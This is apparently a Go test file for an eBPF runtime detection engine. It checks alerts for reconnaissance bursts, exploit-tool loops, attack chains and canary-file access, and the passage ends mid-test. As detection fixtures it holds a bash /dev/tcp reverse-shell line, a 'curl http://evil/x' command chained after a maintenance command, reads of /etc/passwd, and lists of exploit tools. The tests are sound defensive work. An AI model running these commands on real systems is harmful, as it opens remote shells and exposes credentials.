package ebpf

import (
	"fmt"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func behavioralExec(host string, uid uint32, comm string, at time.Time) models.RuntimeEvent {
	return models.RuntimeEvent{
		Kind:      models.RuntimeKindExec,
		HostID:    host,
		Hostname:  host + ".test",
		Timestamp: at,
		UID:       uid,
		Comm:      comm,
	}
}

func behavioralFileOpen(host string, uid uint32, comm, path string, at time.Time) models.RuntimeEvent {
	return models.RuntimeEvent{
		Kind:      models.RuntimeKindFileOpen,
		HostID:    host,
		Hostname:  host + ".test",
		Timestamp: at,
		UID:       uid,
		Comm:      comm,
		FilePath:  path,
	}
}

func alertByRule(alerts []BehavioralAlert, ruleID string) (BehavioralAlert, bool) {
	for _, a := range alerts {
		if a.Match.RuleID == ruleID {
			return a, true
		}
	}
	return BehavioralAlert{}, false
}

func TestBehavioralReconBurst(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	probes := []string{"whoami", "id", "uname", "ip", "netstat", "find"}
	for i, probe := range probes[:5] {
		at := base.Add(time.Duration(i) * time.Second)
		if alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at); len(alerts) != 0 {
			t.Fatalf("unexpected alert after %d probes: %+v", i+1, alerts)
		}
	}
	at := base.Add(5 * time.Second)
	alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probes[5], at), nil, nil, at)
	alert, ok := alertByRule(alerts, RuleAgenticReconBurst)
	if !ok {
		t.Fatalf("sixth distinct probe did not alert: %+v", alerts)
	}
	if alert.Match.Severity != models.SeverityHigh || alert.Match.MITRETechnique != "T1082" {
		t.Errorf("wrong match metadata: %+v", alert.Match)
	}
	if alert.Event.RuleID != RuleAgenticReconBurst || alert.Event.Severity != models.SeverityHigh {
		t.Errorf("synth event not populated: %+v", alert.Event)
	}
	distinct, ok := alert.Evidence["distinct_probes"].([]string)
	if !ok || len(distinct) != 6 {
		t.Fatalf("distinct_probes = %#v", alert.Evidence["distinct_probes"])
	}
	want := []string{"find", "id", "ip", "netstat", "uname", "whoami"}
	for i := range want {
		if distinct[i] != want[i] {
			t.Errorf("distinct_probes not sorted: %#v", distinct)
			break
		}
	}
	if count, _ := alert.Evidence["probe_count"].(int); count != 6 {
		t.Errorf("probe_count = %#v", alert.Evidence["probe_count"])
	}
	if window, _ := alert.Evidence["window_seconds"].(int); window != 30 {
		t.Errorf("window_seconds = %#v", alert.Evidence["window_seconds"])
	}

	// A new probe inside the alert cooldown does not re-alert.
	if alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "ps", at.Add(time.Second)), nil, nil, at.Add(time.Second)); len(alerts) != 0 {
		t.Errorf("unexpected repeat alert: %+v", alerts)
	}
}

func TestBehavioralSudoListOnlyInspectsSudoOptions(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "-l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "sudo -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "-u root -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "sudo -u root -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "--user root -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "--user=root -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "--list"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Args: "sudo -l"},
	}
	for _, evt := range positives {
		if got := reconProbeName(&evt); got != "sudo -l" {
			t.Errorf("reconProbeName(comm=%q args=%q) = %q, want sudo -l", evt.Comm, evt.Args, got)
		}
		if !IsBehavioralCandidate(&evt) {
			t.Errorf("sudo list not a behavioral candidate: comm=%q args=%q", evt.Comm, evt.Args)
		}
	}

	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "ls -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "sudo ls -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "-u root ls -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "sudo -u root ls -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "--user root ls -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "systemctl list-units -l"},
		{Kind: models.RuntimeKindExec, Comm: "sudo", Args: "journalctl -l"},
		{Kind: models.RuntimeKindExec, Comm: "journalctl", Args: "-l"},
	}
	for _, evt := range negatives {
		if got := reconProbeName(&evt); got != "" {
			t.Errorf("reconProbeName(comm=%q args=%q) = %q, want no recon probe", evt.Comm, evt.Args, got)
		}
	}
}

func TestBehavioralReconBurstDoesNotMergeUIDs(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	first := []string{"whoami", "id", "uname"}
	second := []string{"ip", "netstat", "ps"}
	var alerts []BehavioralAlert
	for i := range first {
		at := base.Add(time.Duration(i) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, first[i], at), nil, nil, at)...)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 2000, second[i], at), nil, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); ok {
		t.Fatalf("probes from different UIDs merged: %+v", alerts)
	}
}

func TestBehavioralReconBurstExpires(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat"} {
		at := base.Add(time.Duration(i) * time.Second)
		if alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at); len(alerts) != 0 {
			t.Fatalf("unexpected alert: %+v", alerts)
		}
	}
	at := base.Add(40 * time.Second)
	if alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "ps", at), nil, nil, at); len(alerts) != 0 {
		t.Fatalf("stale probes counted in the window: %+v", alerts)
	}
}

func TestBehavioralReconBurstAllowlist(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	allowlist := []string{"whoami"}

	var alerts []BehavioralAlert
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(time.Duration(i) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), allowlist, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); ok {
		t.Fatalf("allowlisted probe still counted: %+v", alerts)
	}
}

func TestBehavioralReconProbeVariants(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	events := []models.RuntimeEvent{
		behavioralExec("host-1", 1000, "whoami", base),
		behavioralExec("host-1", 1000, "uname", base.Add(time.Second)),
		behavioralExec("host-1", 1000, "ip", base.Add(2*time.Second)),
		{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(3 * time.Second), UID: 1000, Comm: "sudo", Args: "-l"},
	}
	var alerts []BehavioralAlert
	for _, evt := range events {
		alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, evt.Timestamp)...)
	}
	alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "id", base.Add(4*time.Second)), nil, nil, base.Add(4*time.Second))...)
	passwd := behavioralFileOpen("host-1", 1000, "cat", "/etc/passwd", base.Add(5*time.Second))
	alerts = append(alerts, engine.ObserveRuntime("host-1", passwd, nil, nil, passwd.Timestamp)...)

	alert, ok := alertByRule(alerts, RuleAgenticReconBurst)
	if !ok {
		t.Fatalf("mixed recon probes did not alert: %+v", alerts)
	}
	distinct := alert.Evidence["distinct_probes"].([]string)
	seen := map[string]bool{}
	for _, name := range distinct {
		seen[name] = true
	}
	for _, want := range []string{"sudo -l", "/etc/passwd"} {
		if !seen[want] {
			t.Errorf("missing probe %q in %#v", want, distinct)
		}
	}
}

func TestBehavioralExploitLoop(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	tools := []string{"curl", "python3", "wget", "bash", "sh", "perl", "php"}

	for i, tool := range tools {
		at := base.Add(time.Duration(i) * time.Second)
		if alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, tool, at), nil, nil, at); len(alerts) != 0 {
			t.Fatalf("unexpected alert after %d tools: %+v", i+1, alerts)
		}
	}
	at := base.Add(7 * time.Second)
	alerts := engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "nc", at), nil, nil, at)
	alert, ok := alertByRule(alerts, RuleAgenticExploitLoop)
	if !ok {
		t.Fatalf("eighth exploit tool did not alert: %+v", alerts)
	}
	if alert.Match.Severity != models.SeverityHigh || alert.Match.MITRETechnique != "T1059" {
		t.Errorf("wrong metadata: %+v", alert.Match)
	}
	if count, _ := alert.Evidence["event_count"].(int); count != 8 {
		t.Errorf("event_count = %#v", alert.Evidence["event_count"])
	}
	toolsEvidence, _ := alert.Evidence["tools"].([]string)
	if len(toolsEvidence) == 0 || toolsEvidence[0] != "bash" {
		t.Errorf("tools not sorted unique: %#v", toolsEvidence)
	}
}

func TestBehavioralExploitLoopAllowlist(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	allowlist := []string{"curl"}

	var alerts []BehavioralAlert
	for i := 0; i < 7; i++ {
		at := base.Add(time.Duration(i) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "python3", at), allowlist, nil, at)...)
	}
	at := base.Add(8 * time.Second)
	alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "curl", at), allowlist, nil, at)...)
	if _, ok := alertByRule(alerts, RuleAgenticExploitLoop); ok {
		t.Fatalf("allowlisted tool counted toward exploit loop: %+v", alerts)
	}
}

func TestBehavioralAttackChainAuthRecon(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	if alerts := engine.ObserveAuthBurst("host-1", "host-1.test", "1.2.3.4", 5, base); len(alerts) != 0 {
		t.Fatalf("single stage must not chain: %+v", alerts)
	}

	var alerts []BehavioralAlert
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(time.Duration(i+1) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
	}
	alert, ok := alertByRule(alerts, RuleAgenticAttackChain)
	if !ok {
		t.Fatalf("auth burst + recon burst did not chain: %+v", alerts)
	}
	if alert.Match.Severity != models.SeverityCritical || alert.Match.MITRETechnique != "T1059" {
		t.Errorf("wrong chain metadata: %+v", alert.Match)
	}
	stages, _ := alert.Evidence["stages"].([]string)
	want := []string{"auth_burst", "recon_burst"}
	if len(stages) != len(want) || stages[0] != want[0] || stages[1] != want[1] {
		t.Errorf("stages = %#v, want %#v", stages, want)
	}
	if count, _ := alert.Evidence["stage_count"].(int); count != 2 {
		t.Errorf("stage_count = %#v", alert.Evidence["stage_count"])
	}
	details, _ := alert.Evidence["stage_details"].(map[string]string)
	if details["auth_burst"] != "src_ip=1.2.3.4 failed=5" {
		t.Errorf("auth stage detail = %q", details["auth_burst"])
	}
	if window, _ := alert.Evidence["window_seconds"].(int); window != 300 {
		t.Errorf("window_seconds = %#v", alert.Evidence["window_seconds"])
	}
	if alert.Event.RuleID != RuleAgenticAttackChain || alert.Event.HostID != "host-1" {
		t.Errorf("chain event not populated: %+v", alert.Event)
	}

	// Without a new stage, no chain re-alert within the five-minute cooldown.
	quiet := behavioralExec("host-1", 1000, "ls", base.Add(10*time.Second))
	if alerts := engine.ObserveRuntime("host-1", quiet, nil, nil, quiet.Timestamp); len(alerts) != 0 {
		t.Errorf("unexpected chain re-alert: %+v", alerts)
	}
}

func TestBehavioralAttackChainReconCanary(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	canaries := NormalizeCanaryPaths([]string{"/etc/vulnfrog/canary"})

	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(time.Duration(i) * time.Second)
		engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, canaries, at)
	}
	at := base.Add(10 * time.Second)
	alerts := engine.ObserveRuntime("host-1", behavioralFileOpen("host-1", 1000, "cat", "/etc/vulnfrog/canary", at), nil, canaries, at)

	canary, ok := alertByRule(alerts, RuleCanaryAccess)
	if !ok {
		t.Fatalf("canary access not alerted: %+v", alerts)
	}
	if canary.Match.Severity != models.SeverityCritical || canary.Evidence["canary_path"] != "/etc/vulnfrog/canary" {
		t.Errorf("wrong canary alert: %+v", canary)
	}
	if canary.Evidence["comm"] != "cat" {
		t.Errorf("canary comm evidence = %#v", canary.Evidence["comm"])
	}
	chain, ok := alertByRule(alerts, RuleAgenticAttackChain)
	if !ok {
		t.Fatalf("recon + canary did not chain: %+v", alerts)
	}
	stages, _ := chain.Evidence["stages"].([]string)
	if len(stages) != 2 || stages[0] != "canary_access" || stages[1] != "recon_burst" {
		t.Errorf("stages = %#v", stages)
	}
}

func TestBehavioralAttackChainStageExpiry(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	if alerts := engine.ObserveAuthBurst("host-1", "host-1.test", "1.2.3.4", 9, base); len(alerts) != 0 {
		t.Fatalf("unexpected chain: %+v", alerts)
	}
	var alerts []BehavioralAlert
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(6*time.Minute + time.Duration(i)*time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); !ok {
		t.Fatalf("recon burst did not fire: %+v", alerts)
	}
	if _, ok := alertByRule(alerts, RuleAgenticAttackChain); ok {
		t.Fatalf("expired auth stage still correlated: %+v", alerts)
	}
}

func TestBehavioralEngineHostsExpire(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	at := base
	engine.ObserveRuntime("old-host", behavioralExec("old-host", 1000, "id", at), nil, nil, at)
	later := base.Add(6 * time.Minute)
	engine.ObserveRuntime("new-host", behavioralExec("new-host", 1000, "id", later), nil, nil, later)

	engine.mu.Lock()
	defer engine.mu.Unlock()
	if _, ok := engine.hosts["old-host"]; ok {
		t.Error("idle host was not evicted after five minutes")
	}
	if len(engine.hosts) != 1 {
		t.Errorf("tracked hosts = %d, want 1", len(engine.hosts))
	}
}

func TestBehavioralEngineBoundedHosts(t *testing.T) {
	old := maxTrackedHosts
	maxTrackedHosts = 8
	t.Cleanup(func() { maxTrackedHosts = old })

	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	for i := 0; i < 50; i++ {
		at := base.Add(time.Duration(i) * time.Second)
		host := fmt.Sprintf("host-%d", i)
		engine.ObserveRuntime(host, behavioralExec(host, 1000, "id", at), nil, nil, at)
	}

	engine.mu.Lock()
	defer engine.mu.Unlock()
	if len(engine.hosts) != 8 {
		t.Errorf("tracked hosts = %d, want 8", len(engine.hosts))
	}
	if _, ok := engine.hosts["host-0"]; ok {
		t.Error("oldest host should have been evicted")
	}
	if _, ok := engine.hosts["host-49"]; !ok {
		t.Error("newest host should be tracked")
	}
}

func TestCapAlertTimesEvictsOldest(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	alerts := make(map[uint32]time.Time)
	for i := 0; i < maxEventsPerHost+10; i++ {
		alerts[uint32(i)] = base.Add(time.Duration(i) * time.Second)
	}
	capAlertTimes(alerts)
	if len(alerts) != maxEventsPerHost {
		t.Fatalf("alert map size = %d, want %d", len(alerts), maxEventsPerHost)
	}
	if _, ok := alerts[0]; ok {
		t.Error("oldest alert entry was not evicted")
	}
	if _, ok := alerts[uint32(maxEventsPerHost+9)]; !ok {
		t.Error("newest alert entry was evicted")
	}
}

func TestBehavioralEngineEventsCapped(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	for i := 0; i < maxEventsPerHost+88; i++ {
		engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "id", base), nil, nil, base)
	}

	engine.mu.Lock()
	defer engine.mu.Unlock()
	host := engine.hosts["host-1"]
	if host == nil {
		t.Fatal("host missing")
	}
	if len(host.events) > maxEventsPerHost {
		t.Errorf("events per host = %d, cap %d", len(host.events), maxEventsPerHost)
	}
}

func TestBehavioralEngineConcurrent(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	probes := []string{"whoami", "id", "uname", "ip", "netstat", "ps", "find", "curl", "python3", "bash"}

	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(g int) {
			defer wg.Done()
			host := fmt.Sprintf("host-%d", g%4)
			for i := 0; i < 150; i++ {
				at := base.Add(time.Duration(i) * time.Millisecond)
				if i%5 == 0 {
					engine.ObserveAuthBurst(host, host+".test", "10.0.0.1", 3, at)
					continue
				}
				evt := behavioralExec(host, uint32(1000+g), probes[i%len(probes)], at)
				engine.ObserveRuntime(host, evt, nil, nil, at)
			}
		}(g)
	}
	wg.Wait()

	engine.mu.Lock()
	defer engine.mu.Unlock()
	if len(engine.hosts) > maxTrackedHosts {
		t.Errorf("tracked hosts = %d exceeds cap %d", len(engine.hosts), maxTrackedHosts)
	}
}

func TestBehavioralRootMaintenanceExecExempt(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	cases := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available 2>/dev/null || true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -x /usr/lib/needrestart/apt-pinvoke && /usr/lib/needrestart/apt-pinvoke -m u || true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "python3", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 /usr/lib/update-notifier/update-motd-updates-available"},
	}
	for i, evt := range cases {
		if got := exploitToolName(&evt); got != "" {
			t.Errorf("case %d not exempt: tool=%q", i, got)
		}
		engine := NewBehavioralEngine()
		for n := 0; n < 8; n++ {
			at := base.Add(time.Duration(n) * time.Second)
			e := evt
			e.Timestamp = at
			if alerts := engine.ObserveRuntime("host-1", e, nil, nil, at); len(alerts) != 0 {
				t.Errorf("case %d attempt %d unexpected alert: %+v", i, n, alerts)
			}
		}
	}
	notExempt := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available 2>/dev/null || true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available; curl http://evil/x"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available && cat /etc/passwd"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "python3", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 -c 'print(1)' /usr/lib/update-notifier/update-motd-updates-available"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/tmp/sh", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available"},
	}
	for i, evt := range notExempt {
		if got := exploitToolName(&evt); got == "" {
			t.Errorf("notExempt[%d] was wrongly exempt", i)
		}
	}
}

func TestBehavioralBenignLocalScriptRepetition(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	scriptArgs := "python3 /home/hermes/.hermes/bin/ybg_bank.py pools --status open"
	mk := func(comm, args string) models.RuntimeEvent {
		return models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", UID: 1000, Comm: comm, Args: args}
	}
	run := func(t *testing.T, evts []models.RuntimeEvent, wantAlert bool) {
		t.Helper()
		engine := NewBehavioralEngine()
		var alerts []BehavioralAlert
		for i, evt := range evts {
			at := base.Add(time.Duration(i) * time.Second)
			evt.HostID = "host-1"
			evt.Timestamp = at
			alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		if _, ok := alertByRule(alerts, RuleAgenticExploitLoop); ok != wantAlert {
			t.Fatalf("exploit loop alert = %v, want %v (alerts=%+v)", ok, wantAlert, alerts)
		}
	}
	repeat := func(comm, args string) []models.RuntimeEvent {
		out := make([]models.RuntimeEvent, 8)
		for i := range out {
			out[i] = mk(comm, args)
		}
		return out
	}
	run(t, repeat("python3", scriptArgs), false)
	run(t, repeat("python3", "python3 -c 'print(1)'"), true)
	run(t, repeat("python3", "python3 /tmp/exploit.py"), true)
	run(t, repeat("python3", "python3 /home/hermes/.hermes/bin/ybg_bank.py --status http://evil"), true)
	run(t, repeat("python3", "python3 /dev/shm/evil.py"), true)
	run(t, repeat("curl", "curl /home/hermes/script.sh"), true)
	mixed := repeat("python3", scriptArgs)
	mixed[7] = mk("curl", "curl http://evil/x")
	run(t, mixed, true)
	mixedTools := make([]models.RuntimeEvent, 0, 8)
	for i := 0; i < 8; i++ {
		if i%2 == 0 {
			mixedTools = append(mixedTools, mk("python3", scriptArgs))
		} else {
			mixedTools = append(mixedTools, mk("bash", "bash /home/hermes/.hermes/bin/ybg_bank.sh"))
		}
	}
	run(t, mixedTools, true)
}

func TestBehavioralRootRoutineReconExempt(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	routine := []string{"env", "find", "id", "ps", "ss", "uname"}
	observe := func(host string, uid uint32, probes []string) []BehavioralAlert {
		engine := NewBehavioralEngine()
		var alerts []BehavioralAlert
		for i, probe := range probes {
			at := base.Add(time.Duration(i) * time.Second)
			alerts = append(alerts, engine.ObserveRuntime(host, behavioralExec(host, uid, probe, at), nil, nil, at)...)
		}
		return alerts
	}
	if alerts := observe("host-root-routine", 0, routine); len(alerts) != 0 {
		t.Fatalf("routine root plumbing triggered alert: %+v", alerts)
	}
	if alerts := observe("host-root-recon", 0, []string{"env", "find", "id", "whoami", "ip", "netstat"}); func() bool {
		_, ok := alertByRule(alerts, RuleAgenticReconBurst)
		return !ok
	}() {
		t.Fatalf("root recon did not trigger: %+v", alerts)
	}
	if alerts := observe("host-user", 1000, routine); func() bool {
		_, ok := alertByRule(alerts, RuleAgenticReconBurst)
		return !ok
	}() {
		t.Fatalf("uid 1000 six probes did not trigger: %+v", alerts)
	}
}

func TestBehavioralRuleScopedAllowlistDoesNotSuppressOtherRules(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	var alerts []BehavioralAlert
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(time.Duration(i) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), []string{"runtime-memfd-exec:/dev/shm/hstgr."}, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); !ok {
		t.Fatalf("unrelated scoped allowlist suppressed recon burst: %+v", alerts)
	}

	engine = NewBehavioralEngine()
	alerts = nil
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := base.Add(time.Duration(i) * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), []string{"runtime-agentic-recon-burst:whoami"}, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); ok {
		t.Fatalf("recon-scoped allowlisted probe still counted: %+v", alerts)
	}
}

func TestIsBehavioralCandidate(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "whoami"},
		{Kind: models.RuntimeKindExec, Comm: "python3"},
		{Kind: models.RuntimeKindNetConnect, Comm: "curl"},
		{Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/etc/passwd"},
	}
	for _, evt := range positives {
		if !IsBehavioralCandidate(&evt) {
			t.Errorf("expected candidate: %+v", evt)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "ls"},
		{Kind: models.RuntimeKindNetConnect, Comm: "nginx"},
		{Kind: models.RuntimeKindFileOpen, Comm: "cat", FilePath: "/etc/hosts"},
	}
	for _, evt := range negatives {
		if IsBehavioralCandidate(&evt) {
			t.Errorf("unexpected candidate: %+v", evt)
		}
	}
	if IsBehavioralCandidate(nil) {
		t.Error("nil event must not be a candidate")
	}
}

func TestBehavioralBenignLocalScriptHardening(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	run := func(t *testing.T, comm, args string) {
		t.Helper()
		engine := NewBehavioralEngine()
		var alerts []BehavioralAlert
		for i := 0; i < 8; i++ {
			at := base.Add(time.Duration(i) * time.Second)
			evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", UID: 1000, Comm: comm, Args: args, Timestamp: at}
			alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		if _, ok := alertByRule(alerts, RuleAgenticExploitLoop); !ok {
			t.Fatalf("%q was treated as benign: %+v", args, alerts)
		}
	}
	run(t, "python3", "python3 ./rel.py")
	run(t, "sh", "sh -s /home/u/a.sh")
	run(t, "python3", "python3 /home/u/base64;x.py")
}

func TestBehavioralRootReconThreshold(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	observe := func(probes []string) []BehavioralAlert {
		engine := NewBehavioralEngine()
		var alerts []BehavioralAlert
		for i, probe := range probes {
			at := base.Add(time.Duration(i) * time.Second)
			alerts = append(alerts, engine.ObserveRuntime("host-root-threshold", behavioralExec("host-root-threshold", 0, probe, at), nil, nil, at)...)
		}
		return alerts
	}
	nonRoutine := []string{"whoami", "ip", "netstat", "ifconfig", "crontab"}
	for n := 2; n <= 5; n++ {
		if _, ok := alertByRule(observe(nonRoutine[:n]), RuleAgenticReconBurst); ok {
			t.Fatalf("uid=0 with %d non-routine probes fired", n)
		}
	}
	if _, ok := alertByRule(observe([]string{"env", "find", "id", "ps", "ss", "uname"}), RuleAgenticReconBurst); ok {
		t.Fatal("uid=0 with 6 routine probes fired")
	}
	alerts := observe([]string{"env", "find", "id", "ps", "whoami", "ip"})
	if _, ok := alertByRule(alerts, RuleAgenticReconBurst); !ok {
		t.Fatalf("uid=0 with 6 probes and 2 non-routine did not fire: %+v", alerts)
	}
}

func TestIsAgentCollectorChild(t *testing.T) {
	const selfPID uint32 = 4242
	collectors := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps"},
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ss"},
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "dpkg-query", Exe: "/usr/bin/dpkg-query"},
	}
	for i, evt := range collectors {
		if !isAgentCollectorChild(&evt, selfPID) {
			t.Errorf("collector[%d] not recognized", i)
		}
	}
	nonCollectors := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "curl", Exe: "/usr/bin/curl"},
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ps", Exe: "/tmp/evil"},
		{Kind: models.RuntimeKindExec, PPID: selfPID + 1, Comm: "ps", Exe: "/usr/bin/ps"},
		{Kind: models.RuntimeKindFileOpen, PPID: selfPID, Comm: "ps"},
		{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "bash", Exe: "/usr/bin/bash"},
	}
	for i, evt := range nonCollectors {
		if isAgentCollectorChild(&evt, selfPID) {
			t.Errorf("nonCollector[%d] wrongly recognized", i)
		}
	}
	if isAgentCollectorChild(nil, selfPID) || isAgentCollectorChild(&collectors[0], 0) {
		t.Error("nil event or zero self PID must not match")
	}
	malicious := models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"}
	if isAgentCollectorChild(&malicious, selfPID) {
		t.Fatal("malicious child was filtered")
	}
	if match, ok := EvaluateEvent(&malicious); !ok || match.RuleID != RuleReverseShell {
		t.Fatalf("malicious exec from child PID not detected: %q ok=%v", match.RuleID, ok)
	}
}

func TestClassifySensorEventDispatchOrder(t *testing.T) {
	const selfPID uint32 = 4242
	canaries := NormalizeCanaryPaths([]string{"/etc/vulnfrog/canary"})
	cases := []struct {
		name string
		evt  models.RuntimeEvent
		want sensorEventAction
	}{
		{
			"collector ps",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps"},
